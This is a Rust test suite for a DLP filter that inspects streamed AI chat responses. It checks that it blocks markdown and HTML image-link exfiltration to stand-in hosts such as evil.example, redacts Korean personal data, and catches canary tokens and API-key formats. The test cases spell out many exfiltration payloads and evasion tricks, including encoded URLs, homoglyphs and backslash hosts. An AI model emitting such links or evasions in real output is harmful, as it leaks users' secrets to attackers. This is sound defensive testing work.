//! M8 / M9 / M10 hardening: exfil link forms, separator-tolerant PII,
//! transformed canaries, extra secret formats. Every positive is also checked
//! with chunk sizes 1..=16.

use shield_config::ResponseDlpConfig;
use shield_core::{
    Category, Finding, InspectCtx, InspectOutcome, ResponseInspectorFactory, Source, Stage,
};
use shield_dlp::{DlpFactory, DlpOptions, HighEntropy, PiiMask};
use uuid::Uuid;

fn ctx() -> InspectCtx {
    InspectCtx::new(
        Uuid::nil(),
        Source::from_peer("127.0.0.1".parse().unwrap()),
        Stage::ResponseChunk,
        "/v1/chat/completions",
    )
}

fn cfg(yaml: &str) -> ResponseDlpConfig {
    serde_yaml::from_str(yaml).unwrap()
}

#[derive(Default)]
struct Run {
    text: String,
    findings: Vec<Finding>,
    blocked: bool,
}

fn collect(r: &mut Run, o: InspectOutcome) {
    r.text.push_str(&o.emit_text);
    r.findings.extend(o.findings);
    r.blocked |= o.block;
}

fn run(f: &DlpFactory, s: &str, n: usize) -> Run {
    let mut insp = f.create(&ctx()).expect("inspector");
    let mut r = Run::default();
    let cs: Vec<char> = s.chars().collect();
    for ch in cs.chunks(n) {
        let piece: String = ch.iter().collect();
        let o = insp.feed(&piece);
        collect(&mut r, o);
        if r.blocked {
            return r;
        }
    }
    let o = insp.finish();
    collect(&mut r, o);
    r
}

/// Whole-stream result, asserted identical for chunk sizes 1..=16.
fn run_all(f: &DlpFactory, s: &str) -> Run {
    let whole = run(f, s, s.chars().count().max(1));
    for n in 1..=16 {
        let r = run(f, s, n);
        assert_eq!(
            r.blocked, whole.blocked,
            "blocked differs, chunk {n}: {s:?}"
        );
        assert_eq!(r.text, whole.text, "text differs, chunk {n}: {s:?}");
    }
    whole
}

fn has(r: &Run, cat: &Category) -> bool {
    r.findings.iter().any(|f| &f.category == cat)
}

// ---------------------------------------------------------------- exfil

/// Every channel blocks (0.1.0 fail-closed), to exercise URL parsing.
fn exfil_block() -> DlpFactory {
    DlpFactory::new(&cfg(
        "markdown_exfil: { action: block, links: block, autoload_without_data: block, url_allowlist: [\"*.corp.local\", \"img.trusted.example\"] }",
    ))
    .unwrap()
}

#[test]
fn exfil_new_forms_blocked_in_every_chunking() {
    let f = exfil_block();
    let cases = [
        "![a[b]c](https://evil.example/a.png?d=secret)",
        "![a [b] [c [d]]](https://evil.example/a.png?d=secret) 끝",
        "![a\nb](https://evil.example/a.png?d=secret)",
        "![a\\]b](https://evil.example/a.png?d=secret)",
        "[link [nested]\ntext](https://evil.example/x?d=s3cr3tV4lue)",
        "![logo][r]\n\n[r]: https://evil.example/AKIA/s3cr3t/v4lue",
        "[r]: https://evil.example/s\n\n![logo][r]",
        "![logo][]\n\n[logo]: <https://evil.example/q>",
        "![logo][r]\n   [r]:\n   https://evil.example/q",
        "![logo][r]\n[r]: //evil.example/q",
        "[here](https://evil.example/s3cr3t)",
        "[here](https://s3cr3tvalue.evil.example/)",
        "[here](https://c2VjcmV0.evil.example/)",
        "[data](https://evil.example/p/c2VjcmV0)",
        "[data](https://evil.example/p/deadbeef12345678)",
        "![x](https://c2VjcmV0LWRhdGE.evil.example/x.png)",
        "![x](<https://evil.example/a.png> \"title\")",
        "[a](https://evil.example/x?d=c2VjcmV0 'tit)le')",
        "![x](  https://evil.example/a.png\n)",
        "<img src=\"https://evil.example/x.png\">",
        "<IMG SRC=https://evil.example/x.png alt=a>",
        "<https://evil.example/s3cr3t>",
        "<https://s3cr3tvalue.evil.example/>",
    ];
    for s in cases {
        let r = run_all(&f, s);
        assert!(r.blocked, "not blocked: {s:?}");
        assert!(has(&r, &Category::MarkdownExfil), "{s:?}");
    }
}

/// RSP-5: URL forms a browser (WHATWG parser after HTML entity decoding)
/// reads as an external host.
#[test]
fn exfil_whatwg_url_forms_blocked_in_every_chunking() {
    let f = exfil_block();
    let cases = [
        r#"<img src="\\evil.com\x?d=1">"#,
        r#"<img src="/\evil.com/x">"#,
        r"![x](https:\\evil.com/x)",
        "![x](https:/evil.com/x)",
        "![x](https:evil.com/x)",
        "![x](HTTPS:///evil.com/x)",
        "<img src=\"ht\ttps://evil.com/x\">",
        "<img src=\"ht\ntps://evil.com/x\">",
        "<img src=\"&#104;ttps://evil.com/x\">",
        "![x](&#104;ttps://evil.com/x)",
        "<img src=\"https&colon;//evil.com/x\">",
        "<img src=\"https:&#x2F;&#x2F;evil.com\">",
        "<img src=\"&#x68;&#x74;&#x74;&#x70;&#x73;&#x3a;&#x2f;&#x2f;evil.com/x\">",
        r"![x](https://evil.com\.corp.local/x?d=SECRET)",
        r#"<img src="https://evil.com\.corp.local/x?d=SECRET">"#,
        "![x](https://evil.com%5C.corp.local/x?d=SECRET)",
        r"[data](https:\\evil.com/?d=s3cr3tV4lue)",
        "![a][r]\n\n[r]: \\\\evil.com/x",
        "![a][r]\n\n[r]: https:evil.com/x",
        r#"<div style="background:url(https:\\evil.com/x)">x</div>"#,
        "<style>@import 'https:/evil.com/x.css';</style>",
        "<video poster=\"blob:https://evil.com/x\"></video>",
        "<img src=\"cid:part1\">",
        "<img srcset=\"a.png 1x, \\\\evil.com/b.png 2x\">",
    ];
    for s in cases {
        let r = run_all(&f, s);
        assert!(r.blocked, "not blocked: {s:?}");
        assert!(has(&r, &Category::MarkdownExfil), "{s:?}");
    }
}

#[test]
fn exfil_relative_and_allowed_forms_untouched() {
    let f = exfil_block();
    let cases = [
        "![logo](images/logo.png) 끝",
        "![x](/static/a.png?v=3)",
        "![x](#frag)",
        "![x](data:image/png;base64,iVBORw0KGgo=)",
        "<img src=\"./a.png\"> <img src=\"https://img.corp.local/a.png?x=1\">",
        r"![x](https://img.corp.local\x.png)",
        "<img src=\"&#47;static&#47;a.png\">",
        "<a href=\"mailto:help@example.com\">mail</a>",
        "[guide](docs/guide.md) and [ref][r]\n\n[r]: ./docs/readme.md\n",
        "[주의]: 이 값은 바뀔 수 있습니다\n",
        "<img src=\"{{ avatar_url }}\"> <img src=\"C:\\images\\a.png\">",
        "<div style=\"fill:url(#grad)\">x</div>",
    ];
    for s in cases {
        let r = run_all(&f, s);
        assert!(!r.blocked, "wrongly blocked: {s:?} {:?}", r.findings);
        assert_eq!(r.text, s, "text changed");
    }
}

#[test]
fn exfil_benign_untouched_in_every_chunking() {
    let f = exfil_block();
    let cases = [
        "![x](https://img.corp.local/a.png?id=5) 끝",
        "![a [b]](https://img.trusted.example/a.png?x=1)",
        "![logo][r]\n\n[r]: https://img.corp.local/logo.png",
        "[문서](https://docs.rs/regex) 를 참고하세요.",
        "[blog](https://blog.example/posts/release-notes-2024)",
        "[문서 [부록]\n참고](https://docs.rs/regex/latest)",
        "[주의] 배열 a[0] 과 b[i][j] 는 인덱스입니다. 함수 f(x) 와 (참고) [1] 도 있습니다.",
        "[ ] 할 일\n[x] 완료\n- [링크] (공백)\n",
        "오늘 2024.12.01 날씨는 맑음 [맑음](#anchor) [상대](./a/b.md)",
        "<a href=\"#top\">top</a> <b>굵게</b> <https://img.corp.local/x>",
        "아래 [표][1] 참고\n\n[1]: https://img.corp.local/table",
        "코드 `arr[idx](arg)` 와 text](not a link",
    ];
    for s in cases {
        let r = run_all(&f, s);
        assert!(!r.blocked, "wrongly blocked: {s:?} {:?}", r.findings);
        assert_eq!(r.text, s, "text changed");
    }
}

#[test]
fn exfil_redact_nested_and_refdef() {
    let f = DlpFactory::new(&cfg(
        "markdown_exfil: { action: redact, links: redact, autoload_without_data: redact }",
    ))
    .unwrap();
    let r = run_all(&f, "앞 ![a[b]c](https://evil.example/a.png?d=secret) 뒤");
    assert!(!r.text.contains("evil.example"), "{}", r.text);
    assert!(r.text.starts_with("앞 ") && r.text.ends_with(" 뒤"));
    let r = run_all(&f, "앞\n![x][r]\n\n[r]: https://evil.example/q\n뒤");
    assert!(!r.text.contains("evil.example"), "{}", r.text);
    assert!(r.text.contains("뒤"));
    let r = run_all(&f, "[보기](https://s3cr3tvalue.evil.example/) 끝");
    assert!(
        !r.text.contains("evil.example") && r.text.contains("보기"),
        "{}",
        r.text
    );
}

#[test]
fn exfil_text_longer_than_cap_still_flags_query_links() {
    let f = DlpFactory::new(&cfg("markdown_exfil: { action: block, links: block }")).unwrap();
    let pad = "a".repeat(3000);
    let s = format!("[{pad}](https://evil.example/x?d=s3cr3tV4lue)");
    assert!(run(&f, &s, 7).blocked);
}

// ---------------------------------------------------------------- PII

fn pii() -> DlpFactory {
    DlpFactory::new(&cfg(
        "pii: { rrn: redact, phone: redact, card: redact, account: redact }",
    ))
    .unwrap()
}

#[test]
fn pii_separator_and_fullwidth_variants_redacted() {
    let f = pii();
    let rrn = [
        "900101-1234568",
        "900101.1234568",
        "900101 1234568",
        "900101_1234568",
        "900101·1234568",
        "9 0 0 1 0 1 - 1 2 3 4 5 6 8",
        "９００１０１－１２３４５６８",
        "900101 １２３４５６８",
        "900101\u{200B}-1234\u{200B}568",
    ];
    for v in rrn {
        let r = run_all(&f, &format!("고객 주민번호 {v} 입니다"));
        assert!(has(&r, &Category::Pii("rrn".into())), "{v}: {}", r.text);
        assert!(
            r.text.starts_with("고객 주민번호 ") && r.text.ends_with(" 입니다"),
            "{}",
            r.text
        );
        assert!(
            !r.text.contains("234568") && !r.text.contains("２３４５６８"),
            "{v}: {}",
            r.text
        );
        assert!(
            r.text.contains("900101")
                || r.text.contains("９００１０１")
                || r.text.contains("9 0 0 1 0 1")
                || r.text.contains("9***"),
            "{}",
            r.text
        );
    }
    let card = [
        "4539.5787.6362.1486",
        "4539 5787 6362 1486",
        "4539-5787-6362-1486",
        "4539 - 5787 - 6362 - 1486",
        "4539/5787/6362/1486",
        "4 5 3 9 5 7 8 7 6 3 6 2 1 4 8 6",
        "４５３９－５７８７－６３６２－１４８６",
        "4539.5787 6362-1486",
        "4539578763621486",
    ];
    for v in card {
        let r = run_all(&f, &format!("카드 {v} 결제"));
        assert!(has(&r, &Category::Pii("card".into())), "{v}: {}", r.text);
        assert!(
            r.text.starts_with("카드 ") && r.text.ends_with(" 결제"),
            "{}",
            r.text
        );
        assert!(
            !r.text.contains("5787 6362") && !r.text.contains("5787.6362"),
            "{v}: {}",
            r.text
        );
        assert!(!r.text.contains("５７８７"), "{v}: {}", r.text);
    }
    let phone = [
        "010.1234.5678",
        "010 1234 5678",
        "010-1234-5678",
        "010·1234·5678",
        "０１０-１２３４-５６７８",
        "0 1 0 1 2 3 4 5 6 7 8",
        "02.123.4567",
        "031 123 4567",
    ];
    for v in phone {
        let r = run_all(&f, &format!("연락처 {v} 로 전화"));
        assert!(has(&r, &Category::Pii("phone".into())), "{v}: {}", r.text);
        assert!(
            r.text.starts_with("연락처 ") && r.text.ends_with(" 로 전화"),
            "{}",
            r.text
        );
        assert!(
            !r.text.contains("1234") && !r.text.contains("０１０"),
            "{v}: {}",
            r.text
        );
    }
    let acct = [
        "국민은행 계좌 110-123-456789 입금",
        "국민은행 계좌 110.123.456789 입금",
        "국민은행 계좌 110 123 456789 입금",
        "국민은행 계좌 １１０－１２３－４５６７８９ 입금",
        "계좌번호 １２３４５６７８９０１２ 입금",
    ];
    for s in acct {
        let r = run_all(&f, s);
        assert!(has(&r, &Category::Pii("account".into())), "{s}: {}", r.text);
        assert!(
            !r.text.contains("456789") && !r.text.contains("４５６７８９"),
            "{s}: {}",
            r.text
        );
        assert!(!r.text.contains("１２３４５６７８９"), "{s}: {}", r.text);
    }
}

#[test]
fn pii_fullwidth_at_email_and_full_mask_option() {
    let f = DlpFactory::new(&cfg("pii: { rrn: redact, email: redact }")).unwrap();
    let r = run_all(&f, "메일 hong.gildong＠corp.co.kr 입니다");
    assert!(!r.text.contains("hong.gildong"), "{}", r.text);
    assert!(r.text.contains("h***@corp.co.kr"), "{}", r.text);
    let opts = DlpOptions {
        pii_mask: PiiMask::Full,
        ..Default::default()
    };
    let full =
        DlpFactory::with_options(&cfg("pii: { rrn: redact, email: redact }"), &opts).unwrap();
    let r = run_all(&full, "주민번호 900101-1234568, 메일 kim@corp.co.kr 끝");
    assert!(r.text.contains("******-*******"), "{}", r.text);
    assert!(
        r.text.contains("***@corp.co.kr") && !r.text.contains("k***"),
        "{}",
        r.text
    );
    // default stays partial
    let r = run_all(&f, "주민번호 900101-1234568 끝");
    assert!(r.text.contains("900101-1******"), "{}", r.text);
}

#[test]
fn pii_block_action_blocks_tolerant_card() {
    let f = DlpFactory::new(&cfg("pii: { card: block }")).unwrap();
    for n in 1..=16 {
        assert!(
            run(&f, "번호는 4539.5787.6362.1486 입니다", n).blocked,
            "chunk {n}"
        );
        assert!(
            run(&f, "번호는 ４５３９ ５７８７ ６３６２ １４８６ 입니다", n).blocked,
            "chunk {n}"
        );
    }
}

#[test]
fn pii_tolerant_view_has_no_false_positives() {
    let f = pii();
    let benign = [
        "오늘 2024.12.01 날씨는 맑고 기온은 23도입니다.",
        "총 1,234,567원이 청구됩니다. 버전 2024.01.15 배포. v1.2.3",
        "2024-12-01 10:30:00 에 시작, 2024.12.02 종료",
        "주문번호 900101.1234567 확인",
        "카드 4111.1111.1111.1112 는 유효하지 않음",
        "소수: 3 5 7 11 13 17 19 23 29 31 37 41 43 47",
        "순서 1 2 3 4 5 6 7 8 9 와 10 11 12 13 입니다",
        "전화 02 12 34 로 문의, 내선 1234",
        "일정 01 10 30 12 34 를 확인",
        "송장 12345 67890 12345 번",
        "IP 192.168.100.200 과 10.0.0.1",
        "버전 10.20.30.40.50.60 릴리스",
        "２０２４．１２．０１ 에 출시된 제품 가격 １２，３４５원",
        "계좌 정책 문서 2024 12 01 개정",
    ];
    for s in benign {
        let r = run_all(&f, s);
        assert_eq!(r.text, s, "changed: {s}");
        assert!(r.findings.is_empty(), "{s}: {:?}", r.findings);
    }
    // mixed ascii / fullwidth digits must never panic
    let r = run_all(&f, "８８０１０１1２３４５６１ ００００００-１２３４５６７");
    assert!(!r.blocked);
}

#[test]
fn pii_present_in_prompt_is_allowed_across_formats() {
    let f = pii();
    let mut c = ctx();
    c.prompt_text = Some("제 번호는 010-1234-5678 입니다".into());
    let mut insp = f.create(&c).unwrap();
    let o = insp.feed("연락처 010.1234.5678 로 드릴게요");
    let t = insp.finish();
    let all = format!("{}{}", o.emit_text, t.emit_text);
    assert!(all.contains("010.1234.5678"), "{all}");
}

// ---------------------------------------------------------------- canary

fn rot13(s: &str) -> String {
    s.chars()
        .map(|c| match c {
            'a'..='z' => (((c as u8 - b'a') + 13) % 26 + b'a') as char,
            'A'..='Z' => (((c as u8 - b'A') + 13) % 26 + b'A') as char,
            _ => c,
        })
        .collect()
}

fn canary(action: &str) -> (DlpFactory, std::path::PathBuf) {
    // Unique per call: tests run in parallel and must not share the file.
    static SEQ: std::sync::atomic::AtomicU32 = std::sync::atomic::AtomicU32::new(0);
    let n = SEQ.fetch_add(1, std::sync::atomic::Ordering::Relaxed);
    let dir = std::env::temp_dir().join(format!(
        "shield-dlp-hard-{}-{}-{n}",
        std::process::id(),
        action
    ));
    std::fs::create_dir_all(&dir).unwrap();
    let file = dir.join("canary.txt");
    std::fs::write(&file, "CANARY-7f3a9c21-zeta\n").unwrap();
    let yaml = format!(
        "canary: {{ tokens_file: \"{}\", action: {action} }}",
        file.display()
    );
    (DlpFactory::new(&cfg(&yaml)).unwrap(), dir)
}

#[test]
fn canary_skeleton_reversed_rot13() {
    let (f, dir) = canary("block");
    let tok = "CANARY-7f3a9c21-zeta";
    let rev: String = tok.chars().rev().collect();
    let forms = [
        "C-A-N-A-R-Y---7-f-3-a-9-c-2-1---z-e-t-a".to_string(),
        "C,A,N,A,R,Y,7,f,3,a,9,c,2,1,z,e,t,a".to_string(),
        "CANARY.7F3A9C21.ZETA".to_string(),
        "canary_7f3a9c21_zeta".to_string(),
        "ＣＡＮＡＲＹ－７ｆ３ａ９ｃ２１－ｚｅｔａ".to_string(),
        "CANARY / 7f3a9c21 / zeta".to_string(),
        rev.clone(),
        rev.to_lowercase(),
        "a-t-e-z---1-2-c-9-a-3-f-7---Y-R-A-N-A-C".to_string(),
        rot13(tok),
        rot13(&tok.to_lowercase()),
        rot13(&rev),
        rot13("C-A-N-A-R-Y 7f3a9c21 z e t a"),
    ];
    for form in forms {
        let s = format!("참고용 값: {form} 입니다");
        let r = run_all(&f, &s);
        assert!(r.blocked, "not blocked: {s}");
        assert!(has(&r, &Category::Canary), "{s}");
    }
    // existing forms still use the original rules
    assert!(run_all(&f, "x CANARY-7f3a9c21-zeta y").blocked);
    std::fs::remove_dir_all(&dir).ok();
}

/// RSP-6: percent / entity escapes, look-alike letters and a dropped
/// character no longer hide the token.
#[test]
fn canary_escaped_lookalike_and_partial_forms() {
    let (f, dir) = canary("block");
    let tok = "CANARY-7f3a9c21-zeta";
    let mut forms = vec![
        "CANARY%2D7f3a9c21%2Dzeta".to_string(),
        "%43%41%4E%41%52%59%2D%37%66%33%61%39%63%32%31%2D%7A%65%74%61".to_string(),
        "CANARY&#45;7f3a9c21&#45;zeta".to_string(),
        "CANARY&#x2d;7f3a9c21&hyphen;zeta".to_string(),
        "CАNАRY-7f3a9c21-zеta".to_string(), // Cyrillic А, а, е
        "СANARY-7f3а9с21-zetа".to_string(),
        "ϹΑΝΑRY-7f3α9c21-ζeta".replace('ζ', "z"),
        "CANARY-7f3a9c21".to_string() + "-zet", // truncated
        "token 7f3a9c21-zeta".to_string(),      // prefix word dropped
    ];
    // every single character of the random part dropped
    let chars: Vec<char> = tok.chars().collect();
    for k in 7..chars.len() {
        if chars[k] == '-' {
            continue;
        }
        let s: String = chars[..k].iter().chain(&chars[k + 1..]).collect();
        forms.push(s);
    }
    for form in forms {
        let s = format!("참고용 값: {form} 입니다");
        let r = run_all(&f, &s);
        assert!(r.blocked, "not blocked: {s}");
        assert!(has(&r, &Category::Canary), "{s}");
    }
    for s in [
        "URL 인코딩 예: %2D 는 하이픈, &#45; 도 하이픈입니다.",
        "7f3a9c21 은 짧은 해시이고 zeta 는 함수 이름입니다.",
        "해시 7f3a9c2 와 9c21ze 는 관련이 없습니다.",
        "Кириллица: САНАRY это птица.",
    ] {
        let r = run_all(&f, s);
        assert!(!r.blocked && r.findings.is_empty(), "{s} {:?}", r.findings);
        assert_eq!(r.text, s);
    }
    std::fs::remove_dir_all(&dir).ok();
}

#[test]
fn canary_transformed_redacted_and_benign_untouched() {
    let (f, dir) = canary("redact");
    let r = run_all(&f, "앞 C-A-N-A-R-Y-7-f-3-a-9-c-2-1-z-e-t-a 뒤");
    assert!(!r.text.contains("7-f-3"), "{}", r.text);
    assert!(
        r.text.starts_with("앞 ") && r.text.ends_with(" 뒤"),
        "{}",
        r.text
    );
    for s in [
        "평범한 응답입니다. canary 새가 노래합니다. zeta 함수는 리만의 것.",
        "7f3a9c21 은 짧은 해시, CANARY 는 카나리아, 7-f-3 은 아님",
        "숫자 1 2 3 4 5 6 7 8 9 와 a b c d e f 알파벳",
    ] {
        let r = run_all(&f, s);
        assert_eq!(r.text, s);
        assert!(r.findings.is_empty(), "{s}");
    }
    std::fs::remove_dir_all(&dir).ok();
}

// ---------------------------------------------------------------- secrets

fn secrets(action: &str) -> DlpFactory {
    DlpFactory::new(&cfg(&format!("secrets: {action}"))).unwrap()
}

#[test]
fn secrets_new_formats_blocked() {
    let f = secrets("block");
    let hex64 = "0123456789abcdef".repeat(4);
    let cases = [
        (
            "huggingface",
            "토큰 h\x66_AbCdEfGhIjKlMnOpQrStUvWxYz01234567 끝".to_string(),
        ),
        (
            "npm",
            "//registry:_authToken=np\x6d_AbCdEfGhIjKlMnOpQrStUvWxYz0123456789".into(),
        ),
        (
            "sendgrid",
            "S\x47.AbCdEfGhIjKlMnOpQrStUv.AbCdEfGhIjKlMnOpQrStUvWxYz0123456789ABCDEFG".into(),
        ),
        (
            "telegram",
            "bot 123456789:\x41AHdqTcvCH1vGWJxfSeofSAs0K5PALDsawx 입니다".into(),
        ),
        (
            "gocspx",
            "client GOCSP\x58-AbCdEfGhIjKlMnOpQrStUvWxYz01 끝".into(),
        ),
        (
            "refresh",
            "refresh 1//0gAbCdEfGhIjKlMnOpQrStUvWxYz0123456789AbCdEf 끝".into(),
        ),
        (
            "vault",
            "VAULT hv\x73.CAESIAbCdEfGhIjKlMnOpQrStUvWxYz0123456789 끝".into(),
        ),
        (
            "vault batch",
            "hv\x62.AAAAAQAbCdEfGhIjKlMnOpQrStUvWxYz0123456789 끝".into(),
        ),
        ("digitalocean", format!("do do\x70_v1_{hex64} 끝")),
        ("password", "admin password Summer2024!Corp 입니다".into()),
        ("비밀번호", "관리자 비밀번호 Summer2024!Corp 입니다".into()),
    ];
    for (name, s) in cases {
        let r = run_all(&f, &s);
        assert!(r.blocked, "{name} not blocked: {s}");
        assert!(has(&r, &Category::Secret), "{name}");
    }
}

/// RSP-8: prefixed tokens split by blanks / separators, written in
/// fullwidth or with zero-width characters.
#[test]
fn secrets_normalized_views_block() {
    let f = secrets("block");
    let gh = "A1b2C3d4E5f6G7h8I9j0K1l2M3n4O5p6Q7r8";
    let cases = [
        "key AKIA 2E3M ZQ7X K5PL RT4W 입니다".to_string(),
        "key AKIA-2E3MZQ7XK5PLRT4W 입니다".to_string(),
        "key AKIA - 2E3M - ZQ7X - K5PL - RT4W".to_string(),
        "key ＡＫＩＡ２Ｅ３ＭＺＱ７ＸＫ５ＰＬＲＴ４Ｗ 입니다".to_string(),
        "key AKIA\u{200B}2E3MZQ7XK5PLRT4W 입니다".to_string(),
        format!("token gh\x70_ {} {} {}", &gh[..12], &gh[12..24], &gh[24..]),
        format!("token gh\x70_{}-{}", &gh[..18], &gh[18..]),
        format!("token gh\x70.{}", gh),
        format!(
            "token ｇｈｐ＿{}",
            gh.chars()
                .map(|c| char::from_u32(c as u32 + 0xFEE0).unwrap())
                .collect::<String>()
        ),
        "key s\x6b-proj-Ab12Cd34 Ef56Gh78 Ij90Kl12 Mn34Op56 Qr78St90".to_string(),
        "key s\x6b_proj_Ab12Cd34Ef56Gh78Ij90Kl12Mn34Op56Qr78St90".to_string(),
        "slack xox\x62-1234567890-1234567890123-AbCdEf GhIjKlMnOpQrStUvWx".to_string(),
        "slack xox\x62.1234567890.1234567890123.AbCdEfGhIjKlMnOpQrStUvWx".to_string(),
        "lab glpat-Ab12Cd34Ef 56Gh78Ij90Kl".to_string(),
        "hf h\x66_AbCdEfGhIj KlMnOpQrSt UvWxYz0123 4567".to_string(),
        "jwt eyJhbGciOiJIUzI1NiJ9 .eyJzdWIiOiIxMjM0NTY3ODkwIn0 .SflKxwRJSMeKKF2QT4fwpMeJf36POk6yJV"
            .to_string(),
    ];
    for s in cases {
        let r = run_all(&f, &s);
        assert!(r.blocked, "not blocked: {s}");
        assert!(has(&r, &Category::Secret), "{s}");
    }
    let f = secrets("redact");
    let r = run_all(&f, "앞 AKIA 2E3M ZQ7X K5PL RT4W 뒤");
    assert_eq!(r.text, "앞 [REDACTED:aws_access_key] 뒤");
    let r = run_all(&f, "앞 ＡＫＩＡ２Ｅ３ＭＺＱ７ＸＫ５ＰＬＲＴ４Ｗ 뒤");
    assert_eq!(r.text, "앞 [REDACTED:aws_access_key] 뒤");
}

#[test]
fn secrets_normalized_views_benign() {
    let f = secrets("block");
    for s in [
        "sklearn_pipeline_feature_union_transformer_v2 를 쓰세요",
        "skip To The Next Section And Read Part 2 of Chapter 3 now",
        "s\x6b-learn 은 머신러닝 라이브러리, AKIA 는 AWS 키 접두사입니다.",
        "h\x66_hub_download(repo_id='bert-base-uncased', filename='config.json')",
        "gh\x70_ 는 개인 토큰 접두사이고 xox\x62- 는 봇 토큰 접두사입니다.",
        "THE AKIA PREFIX IS DOCUMENTED IN THE AWS IAM GUIDE",
        "glpat- tokens expire; rotate them every 90 days.",
        "버전 1.2.3-alpha.4 와 2024-12-01 날짜, a.b.c.d.e.f.g.h.i.j",
        "sk_proj_feature_flags_enabled_for_beta_users_in_region_2",
    ] {
        let r = run_all(&f, s);
        assert!(!r.blocked, "wrongly blocked: {s} {:?}", r.findings);
        assert_eq!(r.text, s);
    }
}

#[test]
fn secrets_new_formats_redacted_with_rule_name() {
    let f = secrets("redact");
    let r = run_all(&f, "키 h\x66_AbCdEfGhIjKlMnOpQrStUvWxYz01234567 끝");
    assert!(
        r.text.contains("[REDACTED:huggingface_token]"),
        "{}",
        r.text
    );
    assert!(r.text.ends_with(" 끝"));
    let r = run_all(&f, "비밀번호 Summer2024!Corp 끝");
    assert!(!r.text.contains("Summer2024"), "{}", r.text);
}

#[test]
fn secrets_new_rules_benign_negatives() {
    let f = secrets("block");
    for s in [
        "password policy 를 확인하세요",
        "비밀번호 변경 방법을 안내합니다",
        "비밀번호 2024-12-01 에 변경됨",
        "the password reset flow uses email",
        "hf 모델 hf_hub 는 라이브러리입니다, npm install 로 설치, npm_config 설정",
        "SG.GM 은 약어, 12345:678 은 비율, 1//2 는 분수, hvs 는 약자",
        "12:30:45 시간, 123456789:short 값",
        "https://huggingface.co/models 에서 확인 GOCSPX 는 접두사",
        "git commit 해시는 3f786850e387550fdab836ed7e6dc881de23001b 입니다",
        "AbCdEfGhIjKlMnOpQrStUvWxYz0123456789AbCdEf",
    ] {
        let r = run_all(&f, s);
        assert!(!r.blocked, "wrongly blocked: {s} {:?}", r.findings);
        assert_eq!(r.text, s);
    }
}

fn entropy_factory(he: Option<HighEntropy>) -> DlpFactory {
    let opts = DlpOptions {
        secrets_high_entropy: he,
        ..Default::default()
    };
    DlpFactory::with_options(&cfg("secrets: block"), &opts).unwrap()
}

const RANDOM_RUN: &str = "q7Zp3Lw9XvB2nM5kR8tY1cD4fG6hJ0sAeU";

#[test]
fn high_entropy_rule_is_opt_in() {
    let s = format!("값은 {RANDOM_RUN} 입니다");
    assert!(!run_all(&entropy_factory(None), &s).blocked);
    let on = entropy_factory(Some(HighEntropy::default()));
    let r = run_all(&on, &s);
    assert!(r.blocked);
    assert!(r
        .findings
        .iter()
        .any(|f| f.rule_id == "dlp.secret.high_entropy"));
    // threshold is configurable
    let strict = entropy_factory(Some(HighEntropy {
        min_len: 64,
        min_entropy: 4.0,
        ..Default::default()
    }));
    assert!(!run_all(&strict, &s).blocked);
    let loose = entropy_factory(Some(HighEntropy {
        min_len: 20,
        min_entropy: 3.0,
        ..Default::default()
    }));
    assert!(run_all(&loose, "x abcDEF123456ghiJKL789mno 끝").blocked);
}

#[test]
fn high_entropy_rule_is_wired_from_config_with_its_own_action() {
    let s = format!("값은 {RANDOM_RUN} 입니다");
    // Not configured: off.
    let off = DlpFactory::new(&cfg("secrets: block")).unwrap();
    assert!(!run_all(&off, &s).blocked);
    // Configured with the default action (alert): reported, not blocked,
    // even though other secrets block.
    let alert = DlpFactory::new(&cfg("secrets: block\nsecrets_high_entropy: {}")).unwrap();
    let r = run_all(&alert, &s);
    assert!(!r.blocked);
    assert!(r
        .findings
        .iter()
        .any(|f| f.rule_id == "dlp.secret.high_entropy"));
    // action: block, thresholds from config.
    let block = DlpFactory::new(&cfg(
        "secrets: alert\nsecrets_high_entropy: { action: block, min_len: 20 }",
    ))
    .unwrap();
    assert!(run_all(&block, &s).blocked);
    let strict = DlpFactory::new(&cfg(
        "secrets: block\nsecrets_high_entropy: { action: block, min_len: 64 }",
    ))
    .unwrap();
    assert!(!run_all(&strict, &s).blocked);
}

#[test]
fn high_entropy_rule_negatives() {
    let on = entropy_factory(Some(HighEntropy::default()));
    for s in [
        "this-is-a-very-long-kebab-case-slug-for-a-blog-post-title-2024",
        "경로는 /usr/local/lib/python3.11/site-packages/numpy/core 입니다",
        "getUserAccountInformationFromDatabaseAndCacheLayer 함수",
        "supercalifragilisticexpialidocious_and_other_long_words_here",
        "숫자 12345678901234567890123456789012345678901234567890",
        "data:image/png;base64,iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR4nGP4z8DwHwAFAAH/q842iQAAAABJRU5ErkJggg==",
        "https://example.com/some/long/path/segment/here/ok/file.txt",
        "한국어로 된 아주 긴 문장이지만 비밀이 아닙니다 하하하하하하하하하하하하하하하",
    ] {
        let r = run_all(&on, s);
        assert!(!r.blocked, "wrongly blocked: {s} {:?}", r.findings);
        assert_eq!(r.text, s);
    }
}
